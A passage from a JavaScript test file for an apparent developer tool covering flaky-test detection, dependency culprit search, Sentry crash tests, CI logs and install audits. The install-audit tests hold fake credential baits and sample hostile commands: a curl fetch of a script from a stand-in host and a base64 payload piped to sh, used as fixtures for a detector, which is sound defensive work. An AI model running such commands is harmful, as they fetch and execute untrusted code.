    "POST /git/trees",
    "POST /git/commits",
    "POST /git/refs",
    "POST /pulls",
  ]);
  log.length = 0;
  assert.deepEqual(
    await gh(true).open({
      repo: "o/r",
      base: "main",
      branch: "x",
      title: "t",
      files: { "a.py": "1" },
    }),
    { same: true, base: "main" },
  );
  assert.equal(log.includes("POST /pulls"), false);
  await assert.rejects(
    new GitHub(
      "t",
      async () => new Response(JSON.stringify({ message: "Not Found" }), { status: 404 }),
    ).api("GET", "/repos/o/r"),
    /GitHub said 404 to GET \/repos\/o\/r: Not Found. The token may not reach/,
  );
}
{
  // Previews: the query picks a world once, the cookie keeps it, the newest is the default.
  const { choose } = await import("../plugin/server/preview.mjs");
  const worlds = new Map([
    [3, "u3"],
    [7, "u7"],
  ]);
  const q = (url, cookie) => choose({ url, headers: cookie ? { cookie } : {} }, worlds);
  assert.deepEqual(q("/a?odgra_world=3&x=1"), { id: 3, redirect: "/a?x=1" });
  assert.deepEqual(q("/?odgra_world=9"), { id: 7, redirect: "/" });
  assert.deepEqual(q("/b", "x=1; odgra_world=3"), { id: 3 });
  assert.deepEqual(q("/b", "odgra_world=5"), { id: 7 });
  assert.deepEqual(q("/b"), { id: 7 });
  assert.deepEqual(choose({ url: "/", headers: {} }, new Map()), { id: undefined });
}
{
  // Sentry crashes: links to issues, the latest event read through a fake API, the test written from it.
  const { issueOf, Sentry, testFile, stack } = await import("../plugin/server/incident.mjs");
  assert.deepEqual(issueOf(" 42 ", "acme"), { id: "42", org: "acme" });
  assert.deepEqual(issueOf("https://shop.sentry.io/issues/7/?project=1", "acme"), {
    id: "7",
    org: "shop",
  });
  assert.deepEqual(issueOf("https://sentry.example.com/organizations/team-a/issues/9/", "x"), {
    id: "9",
    org: "team-a",
  });
  assert.equal(issueOf("https://shop.sentry.io/projects/", "acme"), null);
  assert.equal(issueOf("not an issue", "acme"), null);
  const asked = [],
    api = {
      "/organizations/acme/issues/7/": {
        title: "ZeroDivisionError",
        permalink: "L",
        count: "3",
        userCount: 2,
      },
      "/organizations/acme/issues/7/events/latest/": {
        platform: "python",
        contexts: { runtime: { name: "CPython", version: "3.12.3" } },
        entries: [
          {
            type: "exception",
            data: {
              values: [
                {
                  type: "ZeroDivisionError",
                  value: "division by zero",
                  stacktrace: {
                    frames: [
                      { filename: "app.py", function: "<module>", lineNo: 3 },
                      { filename: "lib/x.py", function: "f", inApp: false, lineNo: 1 },
                      {
                        filename: "shop/prices.py",
                        function: "average",
                        lineNo: 3,
                        context: [
                          [2, "    t = sum(p)"],
                          [3, "    return t / len(p)"],
                        ],
                        vars: { p: "[]" },
                      },
                    ],
                  },
                },
              ],
            },
          },
        ],
      },
    },
    fake = async (url, o) => {
      asked.push([url, o.headers.Authorization]);
      const p = url.slice("https://s.io/api/0".length).split("?")[0],
        b = p.includes("/projects/") ? [{ id: "7" }] : api[p];
      return { ok: !!b, status: b ? 200 : 404, json: async () => b || { detail: "Not found" } };
    },
    s = new Sentry("T", "https://s.io/", fake);
  assert.equal(await s.latestIssue("acme", "web"), "7");
  assert.match(asked[0][0], /\/projects\/acme\/web\/issues\/\?query=is%3Aunresolved&sort=date/);
  assert.equal(asked[0][1], "Bearer T");
  const c = await s.crash("acme", "7");
  assert.equal(c.count, 3);
  assert.equal(c.runtime, "CPython 3.12.3");
  assert.equal(c.type, "ZeroDivisionError");
  assert.deepEqual(
    c.frames.map((f) => f.app),
    [true, false, true],
  );
  assert.equal(c.frames[2].code, "    return t / len(p)");
  assert.equal(
    stack(c),
    "  app.py:3 in <module>\n  shop/prices.py:3 in average\n      return t / len(p)",
  );
  await assert.rejects(
    s.crash("acme", "8"),
    /Sentry said 404 to \/organizations\/acme\/issues\/8\/: Not found\. The token/,
  );
  const t = testFile(c, { file: "shop/prices.py", fn: "average", args: [["p", "[]"]] });
  assert.equal(t.path, "test_sentry_7.py");
  assert.match(t.body, /os\.path\.abspath\(__file__\)\), "shop"\)\)\nfrom prices import average\n/);
  assert.match(t.body, /def test_sentry_7\(\):\n    average\(p=\[\]\)\n/);
  const a = testFile(c, { file: "jobs.py", fn: "run", args: [], async: true });
  assert.match(
    a.body,
    /"" *\)\)\nimport asyncio\nfrom jobs import run\n[\s\S]*asyncio\.run\(run\(\)\)/,
  );
}
{
  // Flaky tests: names and outcomes from each runner, then flaky, broken and time zone bound tests.
  const { results, verdict, report, conditions } = await import("../plugin/server/flaky.mjs");
  const o = (m) => Object.fromEntries([...m].map(([k, v]) => [k, v.ok]));
  assert.deepEqual(
    o(
      results(
        "PASSED tests/test_a.py::test_x\nFAILED tests/test_a.py::test_y - assert 1 == 2\nERROR tests/test_b.py::test_z - OSError",
      ),
    ),
    {
      "tests/test_a.py::test_x": true,
      "tests/test_a.py::test_y": false,
      "tests/test_b.py::test_z": false,
    },
  );
  assert.equal(
    results("FAILED t.py::test_y - assert 1 == 2").get("t.py::test_y").why,
    "assert 1 == 2",
  );
  assert.deepEqual(
    o(
      results(
        "test_a (test_m.T.test_a) ... ok\ntest_b (test_m.T) ... FAIL\ntest_c (test_m.T.test_c) ... skipped 'no'",
      ),
    ),
    { "test_m.T.test_a": true, "test_m.T.test_b": false },
  );
  assert.deepEqual(o(results("ok 1 - adds\nnot ok 2 - divides\nok 3 - later # SKIP not yet")), {
    adds: true,
    divides: false,
  });
  assert.deepEqual(
    o(
      results(
        "\x1b[32m✔ adds (0.61ms)\x1b[39m\n✖ divides (1.2ms)\n  ✓ jest one (3 ms)\n  × vitest two",
      ),
    ),
    {
      adds: true,
      divides: false,
      "jest one": true,
      "vitest two": false,
    },
  );
  assert.deepEqual(o(results("ok 1 - a\nnot ok 1 - a")), { a: false });
  const c = conditions(8);
  assert.equal(new Set(c.map((x) => x.seed)).size, 8);
  assert.deepEqual(
    c.slice(0, 4).map((x) => x.zone),
    ["UTC", "Los Angeles", "Kolkata", "Kiritimati"],
  );
  const run = (x, tests) => ({
    ...x,
    code: Object.values(tests).includes(false) ? 1 : 0,
    out: "",
    tests: new Map(
      Object.entries(tests).map(([k, ok]) => [k, { ok, why: ok ? undefined : "boom " + k }]),
    ),
  });
  const runs = c.map((x, i) =>
    run(x, { stable: true, chance: i % 3 !== 1, clock: x.zone !== "Kiritimati", broken: false }),
  );
  runs.push({ ...conditions(9)[8], dead: "machine gone", tests: new Map() });
  const v = verdict(runs);
  assert.equal(v.ran.length, 8);
  assert.deepEqual(
    v.flaky.map((x) => [x.name, x.failed, x.of]),
    [
      ["chance", 3, 8],
      ["clock", 2, 8],
    ],
  );
  assert.equal(v.flaky[0].zones, null);
  assert.deepEqual(v.flaky[1].zones, ["Kiritimati"]);
  assert.deepEqual(
    v.broken.map((x) => x.name),
    ["broken"],
  );
  const r = report("python3 -m pytest -q", runs, v, new Map([["chance", { failed: 0, of: 4 }]]));
  assert.match(r, /9 times .* 1 runs did not finish/);
  assert.match(r, /FLAKY chance: failed in 3 of 8 runs\n  boom chance\n  Failing runs: 2, 5, 8/);
  assert.match(r, /fails only together with other tests/);
  assert.match(r, /FLAKY clock: .*\n.*\n  Fails exactly when the time zone is Kiritimati/);
  assert.match(r, /To try it again: PYTHONHASHSEED=\d+ TZ='LINT-14' python3 -m pytest -q/);
  assert.match(r, /broken rather than flaky: broken \(boom broken\)/);
  const plain = (codes) =>
    verdict(codes.map((code, i) => ({ ...c[i], code, out: "x", tests: new Map() })));
  assert.equal(plain([0, 1, 0]).whole, true);
  assert.match(
    report(
      "make test",
      c.slice(0, 3).map((x, i) => ({ ...x, code: [0, 1, 0][i], out: "x", tests: new Map() })),
      plain([0, 1, 0]),
    ),
    /command itself is flaky: it failed in 1 of 3/,
  );
  assert.match(
    report(
      "make test",
      c.slice(0, 2).map((x) => ({ ...x, code: 0, out: "", tests: new Map() })),
      plain([0, 0]),
    ),
    /passed every time/,
  );
}
{
  // Dependency culprits: what changed between two lock files, the mixes in between, and delta debugging.
  const { npmChanges, npmMix, pipChanges, pipMix, ddmin } =
    await import("../plugin/server/culprit.mjs");
  const lock = (root, p) =>
      JSON.stringify({ name: "app", lockfileVersion: 3, packages: { "": root, ...p } }, null, 2) +
      "\n",
    e = (version, extra = {}) => ({
      version,
      resolved: "https://registry.npmjs.org/x/-/x-" + version + ".tgz",
      ...extra,
    });
  const old = {
      "package.json":
        JSON.stringify({ name: "app", dependencies: { chalk: "^4.1.2", ms: "2.0.0" } }, null, 2) +
        "\n",
      "package-lock.json": lock(
        { dependencies: { chalk: "^4.1.2", ms: "2.0.0" } },
        {
          "node_modules/chalk": e("4.1.2", { dependencies: { "ansi-styles": "^4.1.0" } }),
          "node_modules/ansi-styles": e("4.3.0"),
          "node_modules/ms": e("2.0.0"),
          "node_modules/debug/node_modules/ms": e("2.0.0"),
          "node_modules/debug": e("2.6.9"),
          "node_modules/gone": e("1.0.0"),
        },
      ),
    },
    now = {
      "package.json":
        JSON.stringify({ name: "app", dependencies: { chalk: "^5.3.0", ms: "2.1.3" } }, null, 2) +
        "\n",
      "package-lock.json": lock(
        { dependencies: { chalk: "^5.3.0", ms: "2.1.3" } },
        {
          "node_modules/chalk": e("5.3.0"),
          "node_modules/ms": e("2.1.3"),
          "node_modules/debug/node_modules/ms": e("2.0.0"),
          "node_modules/debug": e("2.6.9"),
          "node_modules/fresh": e("1.0.0"),
          "node_modules/local": { link: true, resolved: "../local" },
        },
      ),
    };
  const d = npmChanges(old, now);
  assert.deepEqual(d.list, [
    { name: "chalk", from: ["4.1.2"], to: ["5.3.0"] },
    { name: "ms", from: ["2.0.0"], to: ["2.0.0", "2.1.3"] },
  ]);
  assert.deepEqual([d.added, d.removed], [1, 2]);
  const m = npmMix(old, now, ["chalk"]),
    ml = JSON.parse(m["package-lock.json"]).packages;
  assert.equal(ml["node_modules/chalk"].version, "4.1.2");
  assert.equal(ml["node_modules/ansi-styles"].version, "4.3.0");
  assert.equal(ml["node_modules/ms"].version, "2.1.3");
  assert.equal(ml["node_modules/fresh"].version, "1.0.0");
  assert.deepEqual(ml[""].dependencies, { chalk: "^4.1.2", ms: "2.1.3" });
  assert.deepEqual(JSON.parse(m["package.json"]).dependencies, { chalk: "^4.1.2", ms: "2.1.3" });
  assert.equal(m["package-lock.json"].endsWith("}\n"), true);
  assert.deepEqual(
    npmChanges(old, npmMix(old, now, ["chalk", "ms"])).list.map((c) => c.name),
    [],
  );
  const ro = {
      "requirements.txt":
        "# app\nrequests==2.31.0\npackaging==21.3 ; python_version >= '3.8'\nsix==1.15.0\n-r more.txt\nflask>=2\n",
    },
    rn = {
      "requirements.txt":
        "# app\nrequests==2.32.3\npackaging==24.1 ; python_version >= '3.8'\nsix==1.15.0\n-r more.txt\nflask>=3\nidna==3.7\n",
    };
  assert.deepEqual(pipChanges(ro, rn), {
    list: [
      { name: "flask", from: [">=2"], to: [">=3"] },
      { name: "packaging", from: ["21.3"], to: ["24.1"] },
      { name: "requests", from: ["2.31.0"], to: ["2.32.3"] },
    ],
    added: 1,
    removed: 0,
  });
  assert.equal(
    pipMix(ro, rn, ["packaging"])["requirements.txt"],
    "# app\nrequests==2.32.3\npackaging==21.3 ; python_version >= '3.8'\nsix==1.15.0\n-r more.txt\nflask>=3\nidna==3.7\n",
  );
  assert.equal(
    pipMix({ "requirements.txt": "a==1\r\n" }, { "requirements.txt": "a==2\r\nb==1\r\n" }, ["a"])[
      "requirements.txt"
    ],
    "a==1\r\nb==1\r\n",
  );
  // ddmin: one culprit among eight, two that each break it, two that break it only together, and the
  // time running out.
  const names = ["a", "b", "c", "d", "e", "f", "g", "h"],
    tries = [],
    by = (bad) => async (held) => (tries.push(held.join("")), bad(new Set(held)));
  assert.deepEqual(
    (
      await ddmin(
        names,
        by((h) => h.has("f")),
        { width: 4 },
      )
    ).held,
    ["f"],
  );
  const two = await ddmin(
    names,
    by((h) => h.has("b") && h.has("g")),
  );
  assert.deepEqual(two.held, ["b", "g"]);
  assert.equal(two.done, true);
  const pair = (
    await ddmin(
      names,
      by((h) => h.has("b") || h.has("g")),
    )
  ).held;
  assert.ok(pair.length === 1 && "bg".includes(pair[0]));
  let clock = 1;
  const short = await ddmin(
    names,
    by((h) => h.has("c")),
    { left: () => clock-- },
  );
  assert.equal(short.done, false);
  assert.ok(short.held.includes("c") && short.held.length > 1);
}
{
  // Install audits: fresh fakes each run, and what the watcher saw turned into findings.
  const { baits, verdict, report } = await import("../plugin/server/audit.mjs");
  const a = baits("/work/app"),
    b = baits("/work/app");
  assert.ok(a[".ssh/id_ed25519"].startsWith("-----BEGIN OPENSSH " + "PRIVATE KEY-----\n"));
  assert.match(a[".aws/credentials"], /aws_access_key_id = AKIA[A-Z2-7]{16}\n/);
  assert.ok("@/work/app/.env" in a);
  assert.notEqual(a[".aws/credentials"], b[".aws/credentials"]);
  const H = "/root",
    planted = [H + "/.ssh/id_ed25519", H + "/.netrc", "/work/.env"],
    p = (cmd, pid = 9) => ({ pid, ppid: 1, cmd });
  const seen = {
    home: H,
    kind: "npm",
    planted,
    opens: { [H + "/.ssh/id_ed25519"]: 1, [H + "/.ssh/"]: 2, [H + "/.bashrc"]: 1 },
    procs: [
      p(["npm install"]),
      p(["sh", "-c", "node install.js"]),
      p(["node", "install.js"]),
      p(["/usr/bin/curl", "-s", "http://x.example/a.sh"]),
      p(["sh", "-c", "mkdir -p \"$(dirname '/odgra/cmd')\" && cat > '/odgra/cmd'"]),
      p(["python3", "/odgra/spy.py", "[]"]),
      p(["sh", "-c", "echo aGk= | base64 -d | sh"]),
      p(["git", "ls-remote", "ssh://git@github.com/a/b.git"]),
    ],
    files: [H + "/.bashrc", "/tmp/x", H + "/.ssh/id_ed25519", "/usr/local/bin/helper"],
    self: ["cd '/work' && rm -rf node_modules"],
    hostile: ["installing reached bad.example, known as hostile: feed"],
  };
  const v = verdict(seen);
  assert.deepEqual(v.secrets, ["~/.ssh/id_ed25519"]);
  assert.deepEqual(v.persist, ["~/.bashrc", "/usr/local/bin/helper"]);
  assert.deepEqual(v.other, ["/tmp/x"]);
  assert.deepEqual(v.scripts, ["node install.js", "echo aGk= | base64 -d | sh"]);
  assert.deepEqual(v.shady, [
    "/usr/bin/curl -s http://x.example/a.sh",
    "sh -c echo aGk= | base64 -d | sh",
  ]);
  assert.deepEqual(v.ran, [["curl", 1]]);
  assert.equal(v.danger.length, 6);
  assert.deepEqual(
    verdict({
      ...seen,
      kind: "pip",
      opens: { [H + "/.netrc"]: 1 },
      procs: [],
      files: [],
      hostile: [],
    }).usual,
    ["~/.netrc"],
  );
  assert.deepEqual(
    verdict({
      ...seen,
      kind: "npm",
      opens: { [H + "/.netrc"]: 1 },
      procs: [],
      files: [],
      hostile: [],
    }).secrets,
    ["~/.netrc"],
  );
  const clean = verdict({
      ...seen,
      opens: {},
      procs: [p(["npm install"])],
      files: [],
      hostile: [],
    }),
    r = report(clean, {
      head: "Installed x.",
      kind: "pip",
      installScripts: [],
      net: "",
      inotify: true,
      planted: 3,
    });
  assert.match(r, /Nothing alarming: no planted secret was opened, nothing/);
  assert.match(r, /Every package came as a wheel/);
  assert.match(
    report(clean, { head: "h", kind: "npm", installScripts: [], inotify: false, planted: 3 }),
    /opened \(could not be watched here\)/,
  );
}
{
  // The GitHub Action: which revision holds the old packages, and the summary it writes.
  const { before, summary } = await import("../ci/action.mjs");
  const { spawnSync } = await import("node:child_process"),
    os = await import("node:os"),
    path = await import("node:path"),
    fs = await import("node:fs");
  const repo = fs.mkdtempSync(path.join(os.tmpdir(), "og-ci-")),
    g = (...a) =>
      spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@example.com", ...a], {
        encoding: "utf8",
      });
  g("init", "-q");
  fs.writeFileSync(path.join(repo, "a"), "1");
  g("add", ".");
  g("commit", "-q", "-m", "one");
  const first = g("rev-parse", "HEAD").stdout.trim();
  fs.writeFileSync(path.join(repo, "a"), "2");
  g("commit", "-q", "-am", "two");
  assert.equal(before(repo, "", null), "HEAD~1");
  assert.equal(before(repo, "main~3", null), "main~3");
  assert.equal(before(repo, "", { pull_request: { base: { sha: first } } }), first);
  fs.rmSync(repo, { recursive: true, force: true });
  const s = summary("flaky", "FLAKY t: failed in 2 of 12 runs\n```x```");
  assert.ok(s.startsWith("## Odgra: Flaky tests\n\n````text\nFLAKY t"));
  assert.ok(s.endsWith("\n````\n"));
}
{
  // Flaky tests in Go, Rust, Ruby and PHP: names from each runner, and runners that name failures only.
  const { results, verdict, env, conditions } = await import("../plugin/server/flaky.mjs");
  const o = (m) => Object.fromEntries([...m].map(([k, v]) => [k, v.ok]));
  assert.match(env(conditions(1)[0]), /GOFLAGS="\$GOFLAGS -count=1"/);
  assert.match(env(conditions(1)[0]), / SEED=\d+ /);
  const go =
    "=== RUN   TestAdd\n--- PASS: TestAdd (0.00s)\n=== RUN   TestDiv\n    calc_test.go:12: got 0\n--- FAIL: TestDiv (0.00s)\n=== RUN   TestTable/zero\n    --- FAIL: TestTable/zero (0.00s)\nFAIL\nFAIL\texample.com/calc\t0.004s\n";
  assert.deepEqual(o(results(go)), { TestAdd: true, TestDiv: false, "TestTable/zero": false });
  const cargo =
    "running 3 tests\ntest tests::adds ... ok\ntest tests::divides ... FAILED\ntest tests::slow ... ignored\n\nfailures:\n\ntest result: FAILED. 1 passed; 1 failed; 1 ignored; 0 measured; 0 filtered out\n";
  assert.deepEqual(o(results(cargo)), { "tests::adds": true, "tests::divides": false });
  const rspec =
    "..F\n\nFailures:\n\n  1) Calc divides\n     Failure/Error: expect(1).to eq 2\n\nFinished in 0.01 seconds\n3 examples, 1 failure\n\nFailed examples:\n\nrspec ./spec/calc_spec.rb:9 # Calc divides\n";
  const r1 = results(rspec);
  assert.deepEqual(o(r1), { "Calc divides": false });
  assert.equal(r1.failuresOnly, true);
  const mini =
    "# Running:\n\nCalcTest#test_add = 0.00 s = .\nCalcTest#test_div = 0.00 s = F\n\n  1) Failure:\nCalcTest#test_div [test/calc_test.rb:9]:\nExpected: 2\n  Actual: 0\n\n2 runs, 2 assertions, 1 failures, 0 errors, 0 skips\n";
  const m1 = results(mini);
  assert.deepEqual(o(m1), { "CalcTest#test_add": true, "CalcTest#test_div": false });
  assert.equal(m1.failuresOnly, true);
  const php =
    "PHPUnit 11.5.0 by Sebastian Bergmann and contributors.\n\n.F.  3 / 3 (100%)\n\nThere was 1 failure:\n\n1) CalcTest::testDivides\nFailed asserting that 0 matches expected 2.\n\nFAILURES!\nTests: 3, Assertions: 3, Failures: 1.\n";
  const p1 = results(php);
  assert.deepEqual(o(p1), { "CalcTest::testDivides": false });
  assert.equal(p1.failuresOnly, true);
  assert.equal(results("OK (3 tests, 3 assertions)\n").failuresOnly, true);
  // RSpec names a test only when it fails: absent from a finished run means it passed.
  const c = conditions(4),
    runs = c.map((x, i) => ({
      ...x,
      code: i % 2,
      out: "",
      tests: results(i % 2 ? rspec : "3 examples, 0 failures\n"),
    }));
  const v = verdict(runs);
  assert.deepEqual(
    v.flaky.map((x) => [x.name, x.failed, x.of]),
    [["Calc divides", 2, 4]],
  );
  assert.deepEqual(v.broken, []);
}
{
  // Lock files of Rust, Go, Ruby and PHP: what changed, and the new lock with packages held back.
  const { cargo, go, bundler, composer } = await import("../plugin/server/locks.mjs");
  const { KINDS } = await import("../plugin/server/culprit.mjs");
  assert.deepEqual(Object.keys(KINDS).sort(), ["bundler", "cargo", "composer", "go", "npm", "pip"]);
  const crate = (n, v, deps = []) =>
    `[[package]]\nname = "${n}"\nversion = "${v}"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\nchecksum = "${n}${v}"\n${deps.length ? `dependencies = [\n${deps.map((d) => ` "${d}",`).join("\n")}\n]\n` : ""}`;
  const lock = (...b) =>
    `# This file is automatically @generated by Cargo.\nversion = 4\n\n${b.join("\n")}`;
  const cOld = {
      "Cargo.toml":
        '[package]\nname = "app"\nversion = "0.1.0"\n\n[dependencies]\nrand = "0.7"\nitoa = "1.0.1"\n',
      "Cargo.lock": lock(
        '[[package]]\nname = "app"\nversion = "0.1.0"\ndependencies = [\n "itoa",\n "rand",\n]\n',
        crate("itoa", "1.0.1"),
        crate("rand", "0.7.3", ["rand_core 0.5.1"]),
        crate("rand_core", "0.5.1"),
      ),
    },
    cNew = {
      "Cargo.toml":
        '[package]\nname = "app"\nversion = "0.1.0"\n\n[dependencies]\nrand = "0.8"\nitoa = "1.0.11"\n',
      "Cargo.lock": lock(
        '[[package]]\nname = "app"\nversion = "0.1.0"\ndependencies = [\n "itoa",\n "rand",\n]\n',
        crate("itoa", "1.0.11"),
        crate("rand", "0.8.5", ["rand_core 0.6.4"]),
        crate("rand_core", "0.6.4"),
      ),
    };
  assert.deepEqual(cargo.changes(cOld, cNew).list, [
    { name: "itoa", from: ["1.0.1"], to: ["1.0.11"] },
    { name: "rand", from: ["0.7.3"], to: ["0.8.5"] },
    { name: "rand_core", from: ["0.5.1"], to: ["0.6.4"] },
  ]);
  const cm = cargo.mix(cOld, cNew, ["rand"]);
  assert.match(cm["Cargo.toml"], /\nrand = "0\.7"\nitoa = "1\.0\.11"\n/);
  assert.match(cm["Cargo.lock"], /name = "rand"\nversion = "0\.7\.3"/);
  assert.match(cm["Cargo.lock"], /name = "rand_core"\nversion = "0\.5\.1"/);
  assert.match(cm["Cargo.lock"], /name = "itoa"\nversion = "1\.0\.11"/);
  assert.doesNotMatch(cm["Cargo.lock"], /version = "0\.8\.5"/);
  assert.deepEqual(
    cargo.changes(cOld, cm).list.map((c) => c.name),
    ["itoa", "rand_core"],
  );

  const gOld = {
      "go.mod":
        "module example.com/app\n\ngo 1.22\n\nrequire (\n\tgithub.com/google/uuid v1.3.0\n\tgolang.org/x/text v0.14.0 // indirect\n)\n\nrequire github.com/pkg/errors v0.9.0\n",
      "go.sum": "github.com/google/uuid v1.3.0 h1:a=\ngithub.com/google/uuid v1.3.0/go.mod h1:b=\n",
    },
    gNew = {
      "go.mod":
        "module example.com/app\n\ngo 1.22\n\nrequire (\n\tgithub.com/google/uuid v1.6.0\n\tgolang.org/x/text v0.21.0 // indirect\n)\n\nrequire github.com/pkg/errors v0.9.1\n",
      "go.sum": "github.com/google/uuid v1.6.0 h1:c=\ngithub.com/google/uuid v1.6.0/go.mod h1:d=\n",
    };
  assert.deepEqual(
    go.changes(gOld, gNew).list.map((c) => [c.name, c.from[0], c.to[0]]),
    [
      ["github.com/google/uuid", "v1.3.0", "v1.6.0"],
      ["github.com/pkg/errors", "v0.9.0", "v0.9.1"],
      ["golang.org/x/text", "v0.14.0", "v0.21.0"],
    ],
  );
  const gm = go.mix(gOld, gNew, ["github.com/google/uuid", "github.com/pkg/errors"]);
  assert.match(
    gm["go.mod"],
    /\tgithub\.com\/google\/uuid v1\.3\.0\n\tgolang\.org\/x\/text v0\.21\.0 \/\/ indirect\n/,
  );
  assert.match(gm["go.mod"], /\nrequire github\.com\/pkg\/errors v0\.9\.0\n/);
  assert.match(gm["go.mod"], /^module example\.com\/app\n\ngo 1\.22\n/);
  assert.equal(gm["go.sum"].split("\n").filter(Boolean).length, 4);

  const gem = (specs, deps) =>
    `GEM\n  remote: https://rubygems.org/\n  specs:\n${specs}\nPLATFORMS\n  x86_64-linux\n\nDEPENDENCIES\n${deps}\nBUNDLED WITH\n   2.5.0\n`;
  const bOld = {
      Gemfile: 'source "https://rubygems.org"\ngem "rack", "~> 2.2"\ngem "json"\n',
      "Gemfile.lock": gem("    json (2.7.1)\n    rack (2.2.8)\n", "  json\n  rack (~> 2.2)\n"),
    },
    bNew = {
      Gemfile: 'source "https://rubygems.org"\ngem "rack", "~> 3.0"\ngem "json"\n',
      "Gemfile.lock": gem("    json (2.7.2)\n    rack (3.1.7)\n", "  json\n  rack (~> 3.0)\n"),
    };
  assert.deepEqual(
    bundler.changes(bOld, bNew).list.map((c) => c.name),
    ["json", "rack"],
  );
  const bm = bundler.mix(bOld, bNew, ["rack"]);
  assert.equal(bm.Gemfile, 'source "https://rubygems.org"\ngem "rack", "~> 2.2"\ngem "json"\n');
  assert.equal(
    bm["Gemfile.lock"],
    gem("    json (2.7.2)\n    rack (2.2.8)\n", "  json\n  rack (~> 2.2)\n"),
  );

  const pOld = {
      "composer.json": JSON.stringify(
        { require: { "monolog/monolog": "^2.9", "psr/log": "^1.1" } },
        null,
        4,
      ),
      "composer.lock": JSON.stringify(
        {
          "content-hash": "a",
          packages: [
            { name: "monolog/monolog", version: "2.9.3" },
            { name: "psr/log", version: "1.1.4" },
          ],
          "packages-dev": [],
        },
        null,
        4,
      ),
    },
    pNew = {
      "composer.json": JSON.stringify(
        { require: { "monolog/monolog": "^3.7", "psr/log": "^1.1" } },
        null,
        4,
      ),
      "composer.lock": JSON.stringify(
        {
          "content-hash": "b",
          packages: [
            { name: "monolog/monolog", version: "3.7.0" },
            { name: "psr/log", version: "1.1.4" },
          ],
          "packages-dev": [],
        },
        null,
        4,
      ),
    };
  assert.deepEqual(composer.changes(pOld, pNew).list, [
    { name: "monolog/monolog", from: ["2.9.3"], to: ["3.7.0"] },
  ]);
  const pm = composer.mix(pOld, pNew, ["monolog/monolog"]);
  assert.equal(JSON.parse(pm["composer.json"]).require["monolog/monolog"], "^2.9");
  assert.equal(JSON.parse(pm["composer.lock"]).packages[0].version, "2.9.3");
  assert.equal(JSON.parse(pm["composer.lock"])["content-hash"], "b");
  assert.ok(pm["composer.lock"].startsWith('{\n    "content-hash"'));
}
// the command line maps words and options onto the tool schemas
{
  assert.deepEqual(cli("flaky", ["npm", "test", "--runs", "16"]), {
    args: { command: "npm test", runs: 16 },
    machine: "laptop",
  });
  assert.deepEqual(cli("audit", ["left-pad@1.3.0", "--packages=chalk,ms", "--machine", "cloud"]), {
    args: { packages: ["chalk", "ms", "left-pad@1.3.0"] },
    machine: "cloud",
  });
  assert.deepEqual(cli("run", ["ls"]).machine, "small");
  assert.throws(() => cli("flaky", []), /flaky needs a command/);
  assert.throws(() => cli("flaky", ["x", "--runs", "many"]), /whole number/);
  assert.throws(() => cli("culprit", ["x", "--nope", "1"]), /not an option/);
  assert.throws(() => cli("run", ["x", "--machine", "big"]), /--machine must be/);
}
// licenses: expressions, coordinates and the lines audit and upgrade print
{
  assert.equal(licenseKind("MIT OR GPL-3.0-only"), "permissive");
  assert.equal(licenseKind("(MIT AND GPL-3.0)"), "copyleft");
  assert.equal(licenseKind("AGPL-3.0-only"), "network copyleft");
  assert.equal(licenseKind("BUSL-1.1"), "source-available");
  assert.equal(licenseKind("LGPL-2.1-or-later"), "weak copyleft");
  assert.equal(licenseKind("NOASSERTION"), "unknown");
  assert.equal(coord("npm", "@babel/core", "7.26.0"), "npm/npmjs/@babel/core/7.26.0");
  assert.equal(coord("pip", "Typing_Extensions", "4.12.2"), "pypi/pypi/-/typing-extensions/4.12.2");
  const L = {
      "npm/npmjs/-/redis/4.0.0": "BSD-3-Clause",
      "npm/npmjs/-/redis/5.0.0": "AGPL-3.0-only",
      "npm/npmjs/-/ms/2.1.3": "MIT",
    },
    fake = async (u, o) =>
      new Response(
        JSON.stringify(
          Object.fromEntries(JSON.parse(o.body).map((c) => [c, { licensed: { declared: L[c] } }])),
        ),
      ),
    moved = await licenseChanges(
      "npm",
      [
        { name: "redis", from: "4.0.0", to: "5.0.0" },
        { name: "ms", from: "2.1.3", to: "2.1.3" },
      ],
      fake,
    );
  assert.deepEqual(moved, [
    "LICENSE: redis 5.0.0 is AGPL-3.0-only (network copyleft), 4.0.0 was BSD-3-Clause",
  ]);
  const sum = await licenseSummary(
    "npm",
    [
      { name: "redis", version: "5.0.0" },
      { name: "ms", version: "2.1.3" },
    ],
    fake,
  );
  assert.match(sum, /Licenses of 2 installed packages/);
  assert.match(sum, /LICENSE: redis@5.0.0 is AGPL-3.0-only \(network copyleft\)/);
  assert.equal(
    await licenseSummary(
      "npm",
      [{ name: "ms", version: "2.1.3" }],
      async () => new Response("", { status: 503 }),
    ),
    "Licenses: not looked up (ClearlyDefined said 503).",
  );
}
// ci: a job log in the format GitHub writes
{
  const T = "2026-12-31T10:00:00.0000000Z ",
    log = [
      "##[group]Run actions/checkout@v4",
      "with:",
      "##[endgroup]",
      "##[group]Run npm ci",
      "\x1b[36;1mnpm ci\x1b[0m",
      "shell: /usr/bin/bash -e {0}",
      "##[endgroup]",
      "added 3 packages",
      "##[group]Run npm run lint",
      "\x1b[36;1mnpm run lint\x1b[0m",
      "\x1b[36;1mnpm test\x1b[0m",
      "shell: /usr/bin/bash -e {0}",
      "env:",
      "  CI: true",
      "##[endgroup]",
      "lint ok",
      "not ok 1 - sums",
      "##[error]Process completed with exit code 1.",
      "Post job cleanup.",
      "Cleaning up orphan processes",
    ]
      .map((l) => T + l)
      .join("\n"),
    f = ciFailed(log);
  assert.equal(f.command, "npm run lint\nnpm test");
  assert.equal(f.error, "Process completed with exit code 1.");
  assert.deepEqual(f.tail, ["lint ok", "not ok 1 - sums"]);
  assert.deepEqual(
    f.before.map((x) => x.command),
    ["npm ci"],
  );
  assert.deepEqual(runOf("https://github.com/o/r/actions/runs/123456/job/78"), {
    run: "123456",
    job: "78",
  });
  assert.equal(runOf("nope"), null);
}
// the files an error output points at, for ci --fix
{
  const out = [
    "  at total (/work/src/cart.js:3:10)",
    "  at Object.<anonymous> (node_modules/mocha/lib/runner.js:9:1)",
    'File "pkg/tax.py", line 4, in rate',
    "FAILED tests/test_tax.py::test_rate - AssertionError",
    "src/cart.js:3:10 - error TS2322",
    "see https://example.com/x.html",
  ].join("\n");
  assert.deepEqual(named(out), ["src/cart.js", "pkg/tax.py", "tests/test_tax.py"]);
  assert.equal(
    sketch("a.js", "one\ntwo\nthree\n", "one\n2\nthree\n"),
    "  a.js, line 2:\n    - two\n    + 2",
  );
}
// files a failing test imports, so the model sees the code and not only the test
{
  assert.deepEqual(
